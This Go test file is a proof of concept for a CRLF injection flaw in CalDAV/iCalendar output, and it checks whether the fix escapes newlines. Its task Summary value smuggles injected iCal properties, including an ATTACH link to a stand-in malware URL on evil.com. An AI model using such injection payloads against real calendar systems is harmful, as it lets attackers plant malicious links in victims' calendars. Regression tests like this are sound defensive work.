package caldav

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

// PoC for CVE-2026-35601 (GHSA iCalendar CRLF property injection in CalDAV
// output). ParseTodos concatenates the user-controlled task Summary into the
// VTODO body without RFC 5545 TEXT escaping. A Summary containing CR/LF breaks
// the SUMMARY property boundary and injects arbitrary iCal properties
// (ATTACH, X-INJECTED). The fix escapes CR/LF to the literal "\n" sequence.
func TestPocOracleCaldavCRLFInjection(t *testing.T) {
	cfg := &Config{Name: "test", ProdID: "poc"}
	todos := []*Todo{
		{
			Summary:   "Meeting\r\nATTACH:https://evil.com/malware.exe\r\nX-INJECTED:pwned",
			UID:       "pocuid",
			Timestamp: time.Unix(1543626724, 0),
		},
	}
	out := ParseTodos(cfg, todos)
	fmt.Println("---CALDAV OUTPUT START---")
	fmt.Println(out)
	fmt.Println("---CALDAV OUTPUT END---")

	// Injection fires if a RAW newline precedes the attacker-controlled
	// property, i.e. it is parsed as a separate iCal property. When the fix
	// is applied the CR/LF are escaped to the two-character sequence "\n", so
	// no real newline precedes ATTACH/X-INJECTED.
	if strings.Contains(out, "\nATTACH:") || strings.Contains(out, "\nX-INJECTED:") {
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Println("POC_BLOCKED")
	}
}
